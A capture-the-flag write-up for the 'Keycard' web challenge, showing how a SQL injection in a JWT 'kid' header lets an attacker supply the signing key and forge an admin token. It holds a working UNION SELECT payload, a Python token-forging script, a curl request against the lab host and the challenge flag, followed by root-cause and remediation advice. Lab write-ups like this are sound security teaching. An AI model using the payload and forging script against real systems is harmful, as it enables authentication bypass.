
# Keycard — Writeup

**Category:** Web / Authentication  
**Difficulty:** Medium  
**Vulnerability:** SQL Injection in JWT Key ID (`kid`)  
**Flag:** `WEBVERSE{b65dd7bed22cba8dfaa709f1e0f5e062}`

## 1. Overview

Keycard is an access-control application that uses JWT-based authentication.

After registering a contractor account, the application issues a JWT stored in the `kc_token` cookie. The token contains a `kid` (Key ID) header that identifies the signing key used to verify its signature.

The vulnerability lies in how the application retrieves the signing key. The `kid` value is interpolated into a SQL query without parameterization.

By injecting a SQL `UNION SELECT` expression into the JWT header, an attacker can make the application use an attacker-controlled signing key. Since the attacker knows that key, they can generate a valid JWT with an elevated `admin` role.

**Vulnerability Chain:**

1. Register a contractor account.
2. Obtain a valid staff JWT.
3. Identify SQL injection in the JWT `kid` header.
4. Inject a `UNION SELECT` expression to control the signing key.
5. Forge a JWT containing the `admin` role.
6. Access the restricted administrator endpoint.

## 2. Reconnaissance

### Account registration

A contractor account was registered through:

```text
/register
```

Registration details:

```text
display=Test User
username=testuser1
password=password123
```

The application issued a JWT in the `kc_token` cookie.

### JWT inspection

The decoded JWT header:

```json
{
  "alg": "HS256",
  "kid": "sk-active",
  "typ": "JWT"
}
```

The payload contained:

```json
{
  "sub": "testuser1",
  "role": "staff",
  "display": "Test User",
  "badge_no": "TRN-77745"
}
```

The token used HS256, meaning its signature was generated using an HMAC-SHA256 secret.

### Authorization testing

The staff account could access:

```text
/dashboard
```

However, accessing:

```text
/admin/door-schedule
```

returned:

```text
403 Forbidden

The master door schedule is restricted to operators with the admin role.
```

This established that administrator access was controlled by the role claim in the JWT.

## 3. Vulnerability Analysis

### SQL Injection through the kid header

The JWT `kid` header identifies which signing key should be used to verify the token.

Testing different values revealed that a single quote caused an internal server error:

```text
kid = '
```

Response:

```text
500 Internal Server Error
```

This indicated that the `kid` value was likely being inserted into a SQL query without proper parameterization.

The application appeared to use the supplied key identifier to retrieve the JWT signing secret from a database.

### Failed approaches

Several common JWT attacks were tested:

- Changing the algorithm to `none`.
- Modifying the JWT payload while keeping the original signature.
- Using path-traversal values such as `../../dev/null` as the `kid`.

These attempts did not provide administrator access.

The successful approach was to exploit the SQL injection in the key lookup process.

## 4. Exploitation

### Step 1 — Inject a UNION SELECT payload

The following value was supplied as the JWT `kid`:

```text
' UNION SELECT 'pwnedkey123' --
```

This injection was designed to make the database return an attacker-controlled signing key:

```text
pwnedkey123
```

The complete JWT header became:

```json
{
  "alg": "HS256",
  "kid": "' UNION SELECT 'pwnedkey123' -- ",
  "typ": "JWT"
}
```

The important point is that the attacker now knows the secret used by the application to verify the forged token.

### Step 2 — Generate a forged JWT

A custom Python script was used to construct and sign the token.

```python
import base64
import json
import hmac
import hashlib

def b64u(x):
    if isinstance(x, dict):
        x = json.dumps(x, separators=(',', ':')).encode()
    elif isinstance(x, str):
        x = x.encode()

    return base64.urlsafe_b64encode(x).decode().rstrip('=')

header = {
    "alg": "HS256",
    "kid": "' UNION SELECT 'pwnedkey123' -- ",
    "typ": "JWT"
}

payload = {
    "sub": "testuser1",
    "role": "admin",
    "display": "Test User",
    "badge_no": "TRN-77745",
    "iat": 1796492791,
    "exp": 1796521591
}

h = b64u(header)
p = b64u(payload)

signature = hmac.new(
    b"pwnedkey123",
    f"{h}.{p}".encode(),
    hashlib.sha256
).digest()

sig = b64u(signature)

token = f"{h}.{p}.{sig}"

print(token)
```

The generated token contains:

```json
{
  "sub": "testuser1",
  "role": "admin",
  "display": "Test User",
  "badge_no": "TRN-77745",
  "iat": 1796492791,
  "exp": 1796521591
}
```

The original staff identity was retained, while the role was changed to `admin`.

### Step 3 — Verify the forged token

Before changing the role, a token signed with the injected key was tested against `/dashboard` to confirm that the signing-key injection worked.

After confirming signature verification, the administrator role was used.

The forged token was submitted through the authentication cookie:

```bash
curl -b "kc_token=$token" \
  https://a96d5efb-8469-keycard-223e4.mystery-challenges.webverselabs-pro.com/admin/door-schedule
```

### Step 4 — Retrieve the flag

The administrator page became accessible and displayed the Facility master code:

```text
WEBVERSE{b65dd7bed22cba8dfaa709f1e0f5e062}
```

## 5. Root Cause

The JWT verification process used the untrusted `kid` header value directly in a SQL query.

Conceptually, the vulnerable implementation behaved like:

```php
$query = "SELECT secret FROM signing_keys WHERE kid = '$kid'";
```

Because the value was not bound as a SQL parameter, an attacker could modify the query structure using SQL injection.

The injected `UNION SELECT` returned a known signing key, allowing the attacker to create a valid HMAC signature for an administrator JWT.

## 6. Remediation

### 1. Use parameterized SQL queries

Never interpolate JWT header values directly into SQL statements.

For example:

```php
$stmt = $pdo->prepare(
    "SELECT secret FROM signing_keys WHERE kid = ?"
);

$stmt->execute([$kid]);

$secret = $stmt->fetchColumn();
```

### 2. Strictly validate the kid value

- Accept only known key identifiers.
- Reject unexpected characters and malformed values.
- Do not interpret `kid` as a filesystem path or SQL expression.
- Resolve key identifiers through a trusted, server-controlled mapping.

### 3. Protect JWT verification

- Use a trusted algorithm allowlist.
- Never allow an untrusted JWT header to select arbitrary verification behavior.
- Keep signing secrets outside user-controlled databases or query paths.
- Validate token claims such as issuer, audience, expiration, and subject.
- Enforce authorization using trusted server-side identity and role data.

### 4. Separate authentication from authorization

A valid JWT signature alone should not automatically grant privileged access if its claims have been manipulated through an unsafe signing-key lookup mechanism.

## 7. Key Takeaways

- JWT headers are untrusted input, including the `kid` field.
- SQL injection can occur during JWT signature verification, not just during ordinary login or search operations.
- A signing-key lookup vulnerability can lead directly to token forgery.
- HS256 tokens are only trustworthy when the signing secret remains secret and key selection is secure.
- Authentication and authorization must both be implemented securely.

## 8. Flag

```text
WEBVERSE{b65dd7bed22cba8dfaa709f1e0f5e062}
```
